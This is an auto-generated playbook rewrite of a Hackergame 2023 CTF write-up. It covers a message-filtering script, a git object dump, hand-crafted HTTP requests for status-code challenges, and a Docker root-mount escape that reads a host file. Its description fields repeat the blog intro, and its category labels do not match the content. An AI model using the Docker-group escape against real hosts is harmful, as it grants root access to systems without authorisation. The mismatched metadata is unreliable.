# 关于没做完的题

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-CE632EEBA746C566`
> Repository: USTC-Hackergame/hackergame2023-writeups
> Original path: players/Mivik/wp.md
> Source: https://github.com/USTC-Hackergame/hackergame2023-writeups/blob/8e142735f69af817f0ce323fac6dfc576dd8f8ef/players/Mivik/wp.md
> License: not stated
> Validation: unverified
> Verification: imported
> Category: web_exploitation

**Category:** `web_exploitation`
**Subcategory:** `path_traversal`
**Platform:** Unknown
**Difficulty:** 

## Description

欢迎在我的 个人博客 上查看* 好久没打个人赛了。有了上次在 GeekGame 出题的失败经历，深刻理解了出题人的难处，也为 Hackergame 的题目整体的高质量感到由衷佩服。 这次的比赛和你校期中狠狠撞车，不过想来就算不撞差不多也是做这些题。所以似乎影响不大？ 比赛中途有一些很有趣也很弱智的经历，会顺带记在 writeup 里。 题外话：都给我去听 Violet 😡😡

## Concept

欢迎在我的 个人博客 上查看* 好久没打个人赛了。有了上次在 GeekGame 出题的失败经历，深刻理解了出题人的难处，也为 Hackergame 的题目整体的高质量感到由衷佩服。 这次的比赛和你校期中狠狠撞车，不过想来就算不撞差不多也是做这些题。所以似乎影响不大？ 比赛中途有一些很有趣也很弱智的经历，会顺带记在 writeup 里。 题外话：都给我去听 Violet 😡😡

## Objective

Reproduce the documented solution for 关于没做完的题 and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- 组委会模拟器
- Git? Git!
- 100 - Continue
- 206 - Partial Content

## Tools

python, pwntools, file, binwalk, hashcat, openssl, git, docker, z3, sage

## Phases

### analysis: 组委会模拟器

直接模拟即可。顺带吐槽 python 的 datetime 是真的难用，每次用必查资料，查资料半天还不会。

```python
import requests
from datetime import datetime, timedelta
import time

base = 'http://{target_ip}:10021'

session = 'XXX'

def delete(id):
    url = base + '/api/deleteMessage'
    r = requests.post(url, json={'id': id}, cookies={'session': session})
    print(r.json())

url = base + '/api/getMessages'
r = requests.post(url, data={'id': id}, cookies={'session': session}).json()
st = datetime.fromisoformat(r['server_starttime'])

st = st.replace(tzinfo=None) + timedelta(hours=8)

for id, msg in enumerate(r['messages']):
    delta = (st + timedelta(seconds=msg['delay'])) - datetime.now()
    delta = delta.total_seconds()
    if delta > 0:
        print(delta)
        time.sleep(delta)

    if 'hack[' in msg['text']:
        delete(id)

url = base + '/api/getflag'
r = requests.post(url, cookies={'session': session})
print(r.text)
```

### analysis: Git? Git!

one-liner。 直接翻阅即可找到 flag。

```bash
git cat-file --batch-all-objects --buffer --batch > output.txt
```

### analysis: 100 - Continue

带一个 Expect: 100-Continue 即可。

**Expected:** GET / HTTP/1.1\r\n
Host: example.com\r\n
Expect: 100-Continue\r\n\r\n

### analysis: 206 - Partial Content

请求时带上范围。

Documented artifact:
GET / HTTP/1.1\r\n
Host: example.com\r\n
Range: bytes=0-100\r\n\r\n

### analysis: 304 - Not Modified

加上 If-Modified-Since，注意时间要和返回的 Last-Modified 一模一样。

**Expected:** GET / HTTP/1.1\r\n
Host: example.com\r\n
If-Modified-Since: Tue, 15 Aug 2023 17:03:04 GMT\r\n\r\n

### analysis: 400 - Bad Request

自由发挥。

**Expected:** GET / HTTP/1.1\r\n
wtf\r\n\r\n

### recon: 412 - Precondition Failed

是有一个叫 Precondition 的东西，如果不满足条件就会 412。

**Expected:** GET / HTTP/1.1\r\n
Host: example.com\r\n
If-Match: "wtf"\r\n\r\n

### analysis: 413 - Content Too Large

Content-Length 整大点就好了。

**Expected:** GET / HTTP/1.1\r\n
Content-Length: 1234567890987\r\n
Host: example.\r\n\r\n

### analysis: 416 - Requested Range Not Satisfiable

Range 选取一个不存在的范围。

Documented artifact:
GET / HTTP/1.1\r\n
Host: example.com\r\n
Range: bytes=99999-\r\n\r\n

### analysis: 505 - HTTP Version Not Supported

该版本 nginx 不支持 HTTP/2 可还行。

**Expected:** GET / HTTP/2\r\n
Host: example.com\r\n\r\n

### analysis: 没有状态

实际上就是 HTTP/0.9。

**Expected:** GET /\r\n\r\n

### analysis: Docker For Everyone

Docker 官网说得很明白不能随便乱加组，原因也说明了：可以随意以 root 权限挂载目录。 需要注意的是 flag 是软链接所以要去看真实地址。

```bash
docker run --rm -it --mount type=bind,source=/,target=/host alpine

# inside docker
cat /host/dev/shm/flag
```

## Failed Approaches / Negative Results

- 是有一个叫 Precondition 的东西，如果不满足条件就会 412。

## Source

- Repository: `USTC-Hackergame/hackergame2023-writeups`
- Path: `players/Mivik/wp.md`
- Commit: `8e142735f69af817f0ce323fac6dfc576dd8f8ef`
- URL: https://github.com/USTC-Hackergame/hackergame2023-writeups/blob/8e142735f69af817f0ce323fac6dfc576dd8f8ef/players/Mivik/wp.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
